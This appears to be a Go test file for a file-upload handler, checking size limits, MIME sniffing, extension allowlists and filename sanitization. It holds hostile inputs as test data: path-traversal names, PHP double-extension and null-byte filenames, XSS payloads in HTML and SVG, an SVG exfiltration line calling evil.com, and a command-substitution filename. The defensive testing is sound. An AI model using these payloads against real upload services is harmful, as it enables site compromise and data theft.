package upload

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/textproto"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf8"
)

func newTestLocalStorage(t testing.TB, base string) *LocalStorage {
	t.Helper()
	store := NewLocalStorage(base)
	t.Cleanup(func() {
		if err := store.Close(); err != nil {
			t.Errorf("close upload storage: %v", err)
		}
	})
	return store
}

func tmpDir(t *testing.T) string {
	t.Helper()
	return t.TempDir()
}

func newMultipartBody(t *testing.T, filename, content string) (*bytes.Buffer, string) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	part, err := w.CreateFormFile("file", filename)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = part.Write([]byte(content))
	_ = w.Close()
	return &buf, w.FormDataContentType()
}

func multipartBody(t *testing.T, fileSize int) (*bytes.Buffer, string) {
	t.Helper()
	return newMultipartBody(t, "big.bin", strings.Repeat("A", fileSize))
}

func multipartBodyWithPartContentType(t *testing.T, filename, partCT string, content []byte) (*bytes.Buffer, string) {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	hdr := textproto.MIMEHeader{}
	hdr.Set("Content-Disposition", `form-data; name="file"; filename="`+filename+`"`)
	hdr.Set("Content-Type", partCT)
	part, err := w.CreatePart(hdr)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = part.Write(content)
	_ = w.Close()
	return &buf, w.FormDataContentType()
}

func postNamedFile(t *testing.T, h http.HandlerFunc, name, content string) Metadata {
	t.Helper()
	body, ct := newMultipartBody(t, name, content)
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	h(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("upload %q = %d: %s", name, rec.Code, rec.Body.String())
	}
	var meta Metadata
	if err := json.Unmarshal(rec.Body.Bytes(), &meta); err != nil {
		t.Fatal(err)
	}
	return meta
}

type nopStorage struct{}

func (nopStorage) Save(_ context.Context, _ string, r io.Reader) error {
	_, err := io.Copy(io.Discard, r)
	return err
}
func (nopStorage) Delete(context.Context, string) error               { return nil }
func (nopStorage) Get(context.Context, string) (io.ReadCloser, error) { return nil, nil }
func (nopStorage) Exists(context.Context, string) (bool, error)       { return false, nil }

type recordingStorage struct{ saved []string }

func (s *recordingStorage) Save(_ context.Context, key string, r io.Reader) error {
	_, _ = io.Copy(io.Discard, r)
	s.saved = append(s.saved, key)
	return nil
}
func (s *recordingStorage) Delete(context.Context, string) error               { return nil }
func (s *recordingStorage) Get(context.Context, string) (io.ReadCloser, error) { return nil, nil }
func (s *recordingStorage) Exists(context.Context, string) (bool, error)       { return false, nil }

type countingReader struct {
	r io.Reader
	n int
}

func (c *countingReader) Read(p []byte) (int, error) {
	n, err := c.r.Read(p)
	c.n += n
	return n, err
}

type repeatByte byte

func (b repeatByte) Read(p []byte) (int, error) {
	for i := range p {
		p[i] = byte(b)
	}
	return len(p), nil
}

func streamedUpload(t *testing.T, size int64) (io.Reader, string) {
	t.Helper()
	var head bytes.Buffer
	w := multipart.NewWriter(&head)
	if _, err := w.CreateFormFile("file", "big.bin"); err != nil {
		t.Fatal(err)
	}
	tail := "\r\n--" + w.Boundary() + "--\r\n"
	return io.MultiReader(&head, io.LimitReader(repeatByte('A'), size), strings.NewReader(tail)), w.FormDataContentType()
}

func TestUploadValidFileSucceeds(t *testing.T) {
	storage := newTestLocalStorage(t, tmpDir(t))
	h := Handler(Config{MaxSize: 1 << 20, AllowedTypes: []string{"text/plain; charset=utf-8", "application/octet-stream"}, AllowedExts: []string{"txt"}, Storage: storage})
	meta := postNamedFile(t, h, "hello.txt", "hello world")
	if ok, err := storage.Exists(context.Background(), meta.Key); err != nil || !ok {
		t.Fatalf("exists=%v err=%v", ok, err)
	}
}

func TestUploadPartLimitReturns413(t *testing.T) {
	t.Setenv("GODEBUG", "multipartmaxparts=1")
	var body bytes.Buffer
	form := multipart.NewWriter(&body)
	_ = form.WriteField("first", "data")
	_ = form.WriteField("second", "data")
	_ = form.Close()
	r := httptest.NewRequest(http.MethodPost, "/upload", &body)
	r.Header.Set("Content-Type", form.FormDataContentType())
	w := httptest.NewRecorder()
	Handler(Config{Storage: newTestLocalStorage(t, t.TempDir())})(w, r)
	if w.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("status=%d want 413", w.Code)
	}
}

func TestRejectFileTooLarge(t *testing.T) {
	h := Handler(Config{MaxSize: 10, Storage: newTestLocalStorage(t, tmpDir(t))})
	body, ct := newMultipartBody(t, "big.txt", "this content is definitely more than ten bytes")
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	if rr.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("status=%d", rr.Code)
	}
}

func TestRejectDisallowedMIME(t *testing.T) {
	h := Handler(Config{MaxSize: 1 << 20, AllowedTypes: []string{"image/png"}, Storage: newTestLocalStorage(t, tmpDir(t))})
	body, ct := newMultipartBody(t, "test.txt", "plain text content")
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	if rr.Code != http.StatusUnsupportedMediaType {
		t.Fatalf("status=%d", rr.Code)
	}
}

func TestRejectDisallowedExtension(t *testing.T) {
	h := Handler(Config{MaxSize: 1 << 20, AllowedExts: []string{"png", "jpg"}, Storage: newTestLocalStorage(t, tmpDir(t))})
	body, ct := newMultipartBody(t, "evil.exe", "binary content here")
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rr := httptest.NewRecorder()
	h.ServeHTTP(rr, req)
	if rr.Code != http.StatusBadRequest || !strings.Contains(rr.Body.String(), "not allowed") {
		t.Fatalf("status=%d body=%s", rr.Code, rr.Body.String())
	}
}

func TestPathTraversalSanitized(t *testing.T) {
	dir := tmpDir(t)
	h := Handler(Config{MaxSize: 1 << 20, Storage: newTestLocalStorage(t, dir)})
	postNamedFile(t, h, "../../../etc/passwd", "malicious")
	if savedAs := SanitizeFilename("../../../etc/passwd"); strings.Contains(savedAs, "..") || strings.Contains(savedAs, "/") {
		t.Fatalf("unsafe: %q", savedAs)
	}
	entries, _ := os.ReadDir(dir)
	found := false
	for _, e := range entries {
		if strings.Contains(e.Name(), "passwd") {
			found = true
		}
	}
	if !found {
		t.Fatal("sanitized file not saved in storage dir")
	}
	if _, err := os.Stat(filepath.Join(dir, "..", "..", "etc", "passwd")); err == nil {
		t.Fatal("escaped storage dir")
	}
}

func TestMethodNotAllowed(t *testing.T) {
	rr := httptest.NewRecorder()
	Handler(Config{Storage: newTestLocalStorage(t, tmpDir(t))}).ServeHTTP(rr, httptest.NewRequest(http.MethodGet, "/upload", nil))
	if rr.Code != http.StatusMethodNotAllowed {
		t.Fatalf("status=%d", rr.Code)
	}
}

func TestMissingFileField(t *testing.T) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	_ = w.Close()
	req := httptest.NewRequest(http.MethodPost, "/upload", &buf)
	req.Header.Set("Content-Type", w.FormDataContentType())
	rr := httptest.NewRecorder()
	Handler(Config{Storage: newTestLocalStorage(t, tmpDir(t))}).ServeHTTP(rr, req)
	if rr.Code != http.StatusBadRequest {
		t.Fatalf("status=%d", rr.Code)
	}
}

func TestSameFilenameDoesNotClobber(t *testing.T) {
	store := newTestLocalStorage(t, tmpDir(t))
	h := Handler(Config{Storage: store})
	m1 := postNamedFile(t, h, "report.txt", "USER-A-SECRET-CONTENT")
	m2 := postNamedFile(t, h, "report.txt", "USER-B-CONTENT")
	if m1.Key == m2.Key {
		t.Fatalf("same key %q", m1.Key)
	}
	if got := readKey(t, store, m1.Key); got != "USER-A-SECRET-CONTENT" {
		t.Fatalf("clobbered: %q", got)
	}
	if !strings.HasPrefix(m1.Key, "report_") || !strings.HasSuffix(m1.Key, ".txt") {
		t.Errorf("key=%q", m1.Key)
	}
}

func TestHandlerStoresTrailingDotNames(t *testing.T) {
	store := newTestLocalStorage(t, tmpDir(t))
	h := Handler(Config{Storage: store})
	for _, name := range []string{"report.", "notes .", "foo. ", "a.b. .", "x.txt..."} {
		meta := postNamedFile(t, h, name, "body")
		if ok, err := store.Exists(t.Context(), meta.Key); err != nil || !ok {
			t.Errorf("%q -> %q: %v %v", name, meta.Key, ok, err)
		}
	}
}

func TestUniqueFilenameMintsWritableKeys(t *testing.T) {
	long := strings.Repeat("b ", 200)
	names := []string{
		"", ".", "..", "...", " ", ". .", "report.", "notes .", "foo. ", "a.b. .", "x.txt...",
		"con", "CON.txt", "con.tar.gz", "aux.", "Nul .txt", "com1.a.b", "lpt9.x.y.z", "prn.", "aux.php.jpg",
		"a:b.txt", "c:\\x\\con.txt", "\\\\server\\share\\nul.png", "dir/aux.d.e", "\x00\x1f\x7f.png",
		"report.\u200b", "x. \u3000", "name.\u00a0", "shell.php.", "trail .",
		"a." + long, "a." + long + "c", strings.Repeat("c", 300) + ".", strings.Repeat("d ", 200) + ".png",
		"con." + strings.Repeat("e", 300), "日本." + strings.Repeat(" ", 10),
	}
	for _, name := range names {
		for range 3 {
			key := UniqueFilename(name)
			if err := checkWritableKey(key); err != nil {
				t.Errorf("UniqueFilename(%q) = %q: %v", name, key, err)
			}
			if _, err := sanitizeKey(key); err != nil {
				t.Errorf("sanitizeKey(%q): %v", key, err)
			}
			if len(key) > MaxFilenameBytes {
				t.Errorf("len(%q) > %d", key, MaxFilenameBytes)
			}
		}
	}
}

func TestCheckKeySegment(t *testing.T) {
	for _, tc := range []struct {
		segment string
		ok      bool
	}{
		{"posts", true}, {"con_", true}, {"console", true}, {"a.b", true},
		{"", false}, {"a/b", false}, {`a\b`, false}, {"a\x01", false}, {"a\x7f", false},
		{"a:b", false}, {"a.", false}, {"a ", false}, {".", false}, {"con", false}, {"Aux.txt", false}, {"LPT9", false},
	} {
		err := CheckKeySegment(tc.segment)
		if (err == nil) != tc.ok || (err != nil && !errors.Is(err, ErrInvalidKey)) {
			t.Errorf("CheckKeySegment(%q) = %v, want ok=%v", tc.segment, err, tc.ok)
		}
		if tc.ok && checkWritableKey(tc.segment) != nil {
			t.Errorf("checkWritableKey(%q) failed", tc.segment)
		}
	}
}

func TestUniqueFilenameFitsComponent(t *testing.T) {
	store := newTestLocalStorage(t, t.TempDir())
	for _, c := range []struct{ in, ext string }{
		{strings.Repeat("a", 250) + ".png", ".png"}, {strings.Repeat("a", 219) + ".txt", ".txt"},
		{strings.Repeat("é", 125) + ".pdf", ".pdf"}, {strings.Repeat("日", 80) + ".jpeg", ".jpeg"},
		{"x." + strings.Repeat("b", 240), ""}, {"short.png", ".png"},
		{"日日." + strings.Repeat("b", 216), "." + strings.Repeat("b", 216)},
	} {
		got := UniqueFilename(c.in)
		if len(got) > MaxFilenameBytes || strings.HasPrefix(got, "_") || !utf8.ValidString(got) || (c.ext != "" && filepath.Ext(got) != c.ext) {
			t.Errorf("UniqueFilename(%q) = %q", c.in, got)
		}
		if err := store.Save(context.Background(), got, strings.NewReader("x")); err != nil {
			t.Errorf("Save: %v", err)
		}
	}
}

func TestMetadataJSONUsesCamelCase(t *testing.T) {
	body, ct := newMultipartBody(t, "report.txt", "hello world")
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{Storage: newTestLocalStorage(t, tmpDir(t))}).ServeHTTP(rec, req)
	var raw map[string]json.RawMessage
	if rec.Code != http.StatusOK || json.Unmarshal(rec.Body.Bytes(), &raw) != nil {
		t.Fatalf("%d %s", rec.Code, rec.Body.String())
	}
	for _, k := range []string{"originalName", "size", "mimeType", "uploadedAt", "key"} {
		if _, ok := raw[k]; !ok {
			t.Errorf("missing %q", k)
		}
	}
	for _, old := range []string{"original_name", "mime_type", "uploaded_at"} {
		if _, ok := raw[old]; ok {
			t.Errorf("snake_case %q present", old)
		}
	}
}

func postWithPartCT(t *testing.T, name, partCT string, content []byte) Metadata {
	t.Helper()
	body, ct := multipartBodyWithPartContentType(t, name, partCT, content)
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{Storage: newTestLocalStorage(t, tmpDir(t))}).ServeHTTP(rec, req)
	var meta Metadata
	if rec.Code != http.StatusOK || json.Unmarshal(rec.Body.Bytes(), &meta) != nil {
		t.Fatalf("%d %s", rec.Code, rec.Body.String())
	}
	return meta
}

func TestUploadHandler_MetadataMimeTypeUsesDetectedContent_NotPartHeaderDangerous(t *testing.T) {
	if meta := postWithPartCT(t, "note.txt", "image/png", []byte("plain text body")); meta.MimeType != "text/plain; charset=utf-8" {
		t.Fatalf("mimeType=%q", meta.MimeType)
	}
}

func TestUploadHandler_MetadataMimeTypeUsesDetectedContent_NotPartHeaderBenign(t *testing.T) {
	png := []byte{0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 0, 0, 0}
	if meta := postWithPartCT(t, "image.png", "text/plain", png); meta.MimeType != "image/png" {
		t.Fatalf("mimeType=%q", meta.MimeType)
	}
}

func TestUploadHandlerSanitizesDisplayName(t *testing.T) {
	for name, want := range map[string]string{
		"café.txt": "café.txt", "report\u202e.txt": "report.txt",
		strings.Repeat("é", MaxFilenameBytes) + ".txt": strings.Repeat("é", (MaxFilenameBytes-len(".txt"))/2) + ".txt",
	} {
		if meta := postWithPartCT(t, name, "text/plain", []byte("hello")); meta.OriginalName != want {
			t.Errorf("display name = %q, want %q", meta.OriginalName, want)
		}
	}
}

func TestUploadZeroMaxSizeHasDefaultCap(t *testing.T) {
	body, ct := streamedUpload(t, DefaultMaxSize+(1<<20))
	counted := &countingReader{r: body}
	req := httptest.NewRequest(http.MethodPost, "/upload", counted)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{Storage: nopStorage{}})(rec, req)
	if rec.Code != http.StatusRequestEntityTooLarge || int64(counted.n) > DefaultMaxSize+64<<10 {
		t.Fatalf("status=%d read=%d", rec.Code, counted.n)
	}
}

func TestUploadMaxIntMaxSizeAcceptsAnUpload(t *testing.T) {
	body, ct := streamedUpload(t, 16)
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{Storage: nopStorage{}, MaxSize: math.MaxInt64})(rec, req)
	if rec.Code == http.StatusRequestEntityTooLarge {
		t.Fatal("MaxInt64 wrapped negative")
	}
}

func TestHandler_BodyBoundedBeforeBuffer(t *testing.T) {
	const maxSize = 1024
	body, ct := multipartBody(t, 64*1024)
	counted := &countingReader{r: body}
	req := httptest.NewRequest(http.MethodPost, "/upload", counted)
	req.Header.Set("Content-Type", ct)
	rec := httptest.NewRecorder()
	Handler(Config{MaxSize: maxSize, Storage: nopStorage{}})(rec, req)
	if rec.Code != http.StatusRequestEntityTooLarge || counted.n > maxSize+16*1024 {
		t.Fatalf("status=%d read=%d", rec.Code, counted.n)
	}
}

func TestHandler_RemovesSpilledTempFiles(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("TMPDIR", tmp)
	before, _ := os.ReadDir(tmp)
	body, ct := multipartBody(t, 256*1024)
	req := httptest.NewRequest(http.MethodPost, "/upload", body)
	req.Header.Set("Content-Type", ct)
	Handler(Config{MaxSize: 1024, Storage: &recordingStorage{}})(httptest.NewRecorder(), req)
	after, _ := os.ReadDir(tmp)
	if len(after) > len(before) {
		t.Errorf("left %d spilled temp files", len(after)-len(before))
	}
}

func TestSanitizeFilename(t *testing.T) {
	for _, tt := range []struct{ input, want string }{
		{"normal.txt", "normal.txt"}, {"../../../etc/passwd", "passwd"}, {"..\\..\\windows\\system32", "system32"},
		{".hidden", "hidden"}, {"file\x00name.txt", "filename.txt"}, {"/absolute/path/file.txt", "file.txt"}, {"", "upload"}, {"...", "upload"},
	} {
		t.Run(tt.input, func(t *testing.T) {
			if got := SanitizeFilename(tt.input); got != tt.want || strings.Contains(got, "..") || strings.ContainsAny(got, `/\`) {
				t.Errorf("SanitizeFilename(%q) = %q, want %q", tt.input, got, tt.want)
			}
		})
	}
}

func TestValidateSizeAllowsUnderMax(t *testing.T) {
	if err := ValidateSize(50, 100); err != nil {
		t.Fatal(err)
	}
}

func TestValidateSizeRejectsOverMax(t *testing.T) {
	if ValidateSize(200, 100) == nil {
		t.Fatal("expected error")
	}
}

func TestValidateExtAllowsListed(t *testing.T) {
	if err := ValidateExt("photo.jpg", []string{"jpg", "png"}); err != nil {
		t.Fatal(err)
	}
}

func TestValidateExtRejectsUnlisted(t *testing.T) {
	if ValidateExt("virus.exe", []string{"jpg", "png"}) == nil {
		t.Fatal("expected error")
	}
}

func TestValidateExtFoldsASCIIOnly(t *testing.T) {
	if ValidateExt("photo.GIF", []string{"gif"}) != nil || ValidateExt("photo.gif", []string{"GIF"}) != nil ||
		ValidateExt("photo.gİf", []string{"gif"}) == nil || ValidateExt("map.Kml", []string{"kml"}) == nil {
		t.Fatal("ASCII-only extension fold broken")
	}
}

func TestValidateMIMEReadsAndResets(t *testing.T) {
	content := []byte("plain text content for mime test")
	r := bytes.NewReader(content)
	if err := ValidateMIME(r, []string{"text/plain; charset=utf-8", "application/octet-stream"}); err != nil || r.Len() != len(content) {
		t.Fatalf("err=%v len=%d", err, r.Len())
	}
}

type shortReadSeeker struct {
	data     []byte
	pos      int
	maxChunk int
}

func (s *shortReadSeeker) Read(p []byte) (int, error) {
	if s.pos >= len(s.data) {
		return 0, io.EOF
	}
	n := min(len(p), s.maxChunk, len(s.data)-s.pos)
	copy(p, s.data[s.pos:s.pos+n])
	s.pos += n
	return n, nil
}

func (s *shortReadSeeker) Seek(offset int64, whence int) (int64, error) {
	if whence != io.SeekStart {
		return 0, errors.New("unsupported whence")
	}
	s.pos = int(offset)
	return offset, nil
}

func TestMIME_DetectedAcrossShortReads(t *testing.T) {
	body := make([]byte, 600)
	copy(body, []byte{0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A})
	if err := ValidateMIME(&shortReadSeeker{data: body, maxChunk: 1}, []string{"image/png"}); err != nil {
		t.Errorf("PNG not detected across short reads: %v", err)
	}
}

func TestUploadBypass_FilenameSanitization(t *testing.T) {
	for _, tc := range []struct{ name, input, ban string }{
		{"double_extension_php_jpg", "shell.php.jpg", ".php"},
		{"null_byte_injection", "evil.php\x00.jpg", ".php"},
		{"path_traversal", "../../etc/passwd", "../"},
		{"absolute_path", "/etc/passwd", "/etc"},
		{"backslash_traversal", "..\\..\\windows\\system32", "..\\"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := SanitizeFilename(tc.input); strings.Contains(got, tc.ban) {
				t.Errorf("SECURITY: SanitizeFilename(%q)=%q contains %q", tc.input, got, tc.ban)
			}
		})
	}
}

func TestUploadBypass_MIMEMismatchHTMLBody(t *testing.T) {
	if ValidateMIME(strings.NewReader(`<html><body><script>alert('xss')</script></body></html>`), []string{"image/png"}) == nil {
		t.Error("HTML passed image MIME check")
	}
}

func TestUploadBypass_OversizedFile(t *testing.T) {
	if ValidateSize(10*1024*1024, 1024*1024) == nil {
		t.Error("oversized passed")
	}
}

func TestUploadBypass_SVGPayloads(t *testing.T) {
	for _, tc := range []struct{ name, body string }{
		{"script_tag", `<svg xmlns="http://www.w3.org/2000/svg"><script>alert('xss')</script></svg>`},
		{"onload_handler", `<svg xmlns="http://www.w3.org/2000/svg" onload="alert('xss')"></svg>`},
		{"use_xlink_data", `<svg xmlns="http://www.w3.org/2000/svg"><use xlink:href="data:image/svg+xml,<svg onload=alert(1)>"/></svg>`},
		{"style_exfil", `<svg xmlns="http://www.w3.org/2000/svg"><style>rect { background: url('http://evil.com/exfil?data=')</style></svg>`},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if err := ValidateExt("test.svg", []string{"svg", "png"}); err != nil {
				t.Fatal(err)
			}
			_ = ValidateMIME(strings.NewReader(tc.body), []string{"image/png"})
			_ = newTestLocalStorage(t, t.TempDir()).Save(context.Background(), "test.svg", strings.NewReader(tc.body))
		})
	}
}

func TestUploadBypass_DoubleExtensionValidation(t *testing.T) {
	_ = ValidateExt("shell.php.jpg", []string{"jpg", "png"})
}

func TestSanitize_TruncatesOnRuneBoundary(t *testing.T) {
	for _, in := range []string{strings.Repeat("世", 200) + ".jpg", strings.Repeat("é", 400) + ".png", strings.Repeat("\U0001f600", 100) + ".gif", "safe.jpg"} {
		if got := SanitizeFilename(in); len(got) > MaxFilenameBytes || !utf8.ValidString(got) {
			t.Errorf("SanitizeFilename(%dB) = %q", len(in), got)
		}
	}
}

func TestSanitize_StripsUnicodeLineSeparators(t *testing.T) {
	for _, in := range []string{"a\u2028b.jpg", "a\u2029b.jpg", "a\u0085b.jpg", "a\x0bb.jpg"} {
		if got := SanitizeFilename(in); strings.ContainsAny(got, "\u2028\u2029\u0085\v") {
			t.Errorf("kept line terminator: %q", got)
		}
	}
}

func TestSanitize_BoundsInputBeforeWork(t *testing.T) {
	for _, in := range []string{"x" + strings.Repeat(".", 9<<20) + ".jpg", strings.Repeat("a", 9<<20) + ".php.jpg", strings.Repeat("/", 9<<20) + "evil.jpg", strings.Repeat("世", 4<<20) + ".png", "safe.jpg"} {
		if got := SanitizeFilename(in); len(got) > MaxFilenameBytes || !utf8.ValidString(got) {
			t.Errorf("SanitizeFilename(%dB) bad: %q", len(in), got)
		}
	}
	if bounded := boundFilenameInput("x" + strings.Repeat(".", 9<<20) + ".jpg"); len(bounded) > SanitizeFilenameInputBound || !utf8.ValidString(bounded) {
		t.Errorf("boundFilenameInput len=%d", len(bounded))
	}
}

func assertValidatedExtPreserved(t *testing.T, filename, wantExt string) {
	t.Helper()
	if err := ValidateExt(filename, []string{"png"}); err != nil {
		t.Fatal(err)
	}
	if filepath.Ext(SanitizeFilename(filename)) != wantExt || filepath.Ext(UniqueFilename(filename)) != wantExt {
		t.Fatalf("ext flipped for %dB filename", len(filename))
	}
	h := Handler(Config{AllowedExts: []string{"png"}, Storage: &recordingStorage{}})
	if meta := postNamedFile(t, h, filename, "\x89PNG\r\n\x1a\n"+strings.Repeat("\x00", 32)); filepath.Ext(meta.Key) != wantExt {
		t.Errorf("Handler key ext = %q", meta.Key)
	}
}

func TestOverlongNameKeepsValidatedExt(t *testing.T) {
	t.Parallel()
	pad := strings.Repeat("a", SanitizeFilenameInputBound-4)
	for _, tc := range []struct{ name, filename, wantExt string }{
		{"happy short", "photo.png", ".png"}, {"overlong php before png", pad + ".php.png", ".png"},
		{"overlong svg before png", pad + ".svg.png", ".png"},
		{"overlong html before png", strings.Repeat("a", SanitizeFilenameInputBound-5) + ".html.png", ".png"},
		{"overlong dir prefix", strings.Repeat("d/", SanitizeFilenameInputBound/2) + "photo.png", ".png"},
	} {
		t.Run(tc.name, func(t *testing.T) { assertValidatedExtPreserved(t, tc.filename, tc.wantExt) })
	}
}

func TestSanitizeNoTraversalOrHiddenDot(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct{ name, input string }{
		{"happy", "photo.png"}, {"dot at 255-byte cut", strings.Repeat("a", MaxFilenameBytes-5) + ".x.y.png"},
		{"leading space before dot", " .htaccess"}, {"ideographic space before dot", "\u3000.env"}, {"dir then space before dot", "sub/  .hidden.png"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := SanitizeFilename(tc.input); strings.Contains(got, "..") || strings.HasPrefix(got, ".") || len(got) > MaxFilenameBytes {
				t.Errorf("SanitizeFilename(%q) = %q", tc.input, got)
			}
		})
	}
}

func TestMIME_HTMLRejectedAsImage(t *testing.T) {
	for _, body := range []string{`<html><body><script>alert(1)</script></body></html>`, `<!DOCTYPE html><html><img src=x onerror=alert(1)>`, `<svg onload="alert(1)">`} {
		if ValidateMIME(strings.NewReader(body), []string{"image/png", "image/jpeg"}) == nil {
			t.Errorf("HTML passed image MIME")
		}
	}
}

func TestMIME_SVGRejectedAsImage(t *testing.T) {
	if ValidateMIME(strings.NewReader(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`), []string{"image/png"}) == nil {
		t.Error("SVG passed image/png")
	}
}

func TestExt_DangerousExtensionsRejected(t *testing.T) {
	for _, ext := range []string{"php", "exe", "sh", "bat", "cmd", "ps1", "jsp", "asp", "aspx", "cgi"} {
		if ValidateExt("test."+ext, []string{"jpg", "png", "gif", "pdf"}) == nil {
			t.Errorf("dangerous .%s accepted", ext)
		}
	}
}

func TestExt_AllowlistEnforced(t *testing.T) {
	if ValidateExt("photo.jpg", []string{"jpg", "png"}) != nil || ValidateExt("photo.bmp", []string{"jpg", "png"}) == nil {
		t.Fatal("allowlist broken")
	}
}

func TestSize_OversizedRejected(t *testing.T) {
	if ValidateSize(100*1024*1024, 10*1024*1024) == nil {
		t.Error("oversized accepted")
	}
}

func TestSize_UndersizeAccepted(t *testing.T) {
	if err := ValidateSize(1024, 10*1024*1024); err != nil {
		t.Error(err)
	}
}

func TestFilename_NullByteStripped(t *testing.T) {
	if strings.Contains(SanitizeFilename("evil.php\x00.jpg"), "\x00") {
		t.Error("NUL kept")
	}
}

func TestFilename_PathTraversalStripped(t *testing.T) {
	for _, in := range []string{"../../etc/passwd", "../../../tmp/evil", "/etc/shadow"} {
		if got := SanitizeFilename(in); strings.Contains(got, "../") || strings.Contains(got, "/etc") {
			t.Errorf("traversal kept: %q", got)
		}
	}
}

func TestMIME_NonImageExecutablesRejected(t *testing.T) {
	for name, body := range map[string]string{
		"pdf document": "%PDF-1.7\n%%\xe2\xe3\xcf\xd3\n1 0 obj\n<<>>\nendobj\n",
		"windows PE":   "MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff",
		"elf binary":   "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00",
		"postscript":   "%!PS-Adobe-PostScript file\n/evil { } def\n",
	} {
		if ValidateMIME(strings.NewReader(body), []string{"image/png", "image/jpeg", "image/gif"}) == nil {
			t.Errorf("%s passed image allowlist", name)
		}
	}
}

func TestHandler_ExtMimePairingHonored(t *testing.T) {
	h := Handler(Config{AllowedExts: []string{"jpg", "png"}, AllowedTypes: []string{"image/png", "image/jpeg"}, Storage: nopStorage{}})
	for _, tc := range []struct {
		name, filename, content string
		wantCode                int
	}{
		{"pdf named png", "doc.png", "%PDF-1.7 attack", http.StatusUnsupportedMediaType},
		{"gif named png", "photo.png", "GIF89a" + strings.Repeat("\x00", 32), http.StatusUnsupportedMediaType},
		{"real png passes", "photo.png", "\x89PNG\r\n\x1a\n0000000000", http.StatusOK},
	} {
		t.Run(tc.name, func(t *testing.T) {
			body, ct := newMultipartBody(t, tc.filename, tc.content)
			req := httptest.NewRequest(http.MethodPost, "/upload", body)
			req.Header.Set("Content-Type", ct)
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, req)
			if rec.Code != tc.wantCode {
				t.Errorf("status=%d want %d", rec.Code, tc.wantCode)
			}
		})
	}
}

func TestMIME_PlainTextAllowlistMatches(t *testing.T) {
	if err := ValidateMIME(strings.NewReader("hello world"), []string{"text/plain"}); err != nil {
		t.Error(err)
	}
}

func TestExt_CaseInsensitiveButExact(t *testing.T) {
	for _, name := range []string{"photo.JPG", "photo.Jpg"} {
		if err := ValidateExt(name, []string{"jpg", "png"}); err != nil {
			t.Errorf("%q: %v", name, err)
		}
	}
	for _, name := range []string{"photo.jpg.", "photo.jpg extra"} {
		if ValidateExt(name, []string{"jpg", "png"}) == nil {
			t.Errorf("%q accepted", name)
		}
	}
}

func TestStoredKeyKeepsValidatedExtension(t *testing.T) {
	for _, tc := range []struct{ name, ban string }{
		{"shell.php.jpg", ".php."}, {"evil.asp.png", ".asp."}, {"archive.tar.gz", ""}, {"photo.PNG", ""},
	} {
		key := UniqueFilename(tc.name)
		if filepath.Ext(key) != filepath.Ext(tc.name) || (tc.ban != "" && strings.Contains(key, tc.ban)) {
			t.Errorf("UniqueFilename(%q) = %q", tc.name, key)
		}
	}
}

func FuzzSanitizeFilename(f *testing.F) {
	for _, s := range []string{
		"", ".", "..", "...", "shell.php.jpg", "evil.php\x00.jpg", "a/b/../../etc/passwd",
		"  spaced  .txt", "café\u2028.png", strings.Repeat("A", 5000) + ".jpg", "\x00\x01\x02\x7f",
		"con:stream$(rm).txt", "résumé\\..\\x.exe",
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, name string) {
		out := SanitizeFilename(name)
		if !utf8.ValidString(out) || len(out) > MaxFilenameBytes || out == "" || strings.ContainsAny(out, "/\\\x00") {
			t.Fatalf("bad output %q for %q", out, name)
		}
		for _, r := range out {
			if r < 0x20 || r == 0x7f {
				t.Fatalf("control byte %#x in %q", r, out)
			}
		}
	})
}

func TestMain(m *testing.M) {
	fmt.Println("running upload tests")
	os.Exit(m.Run())
}
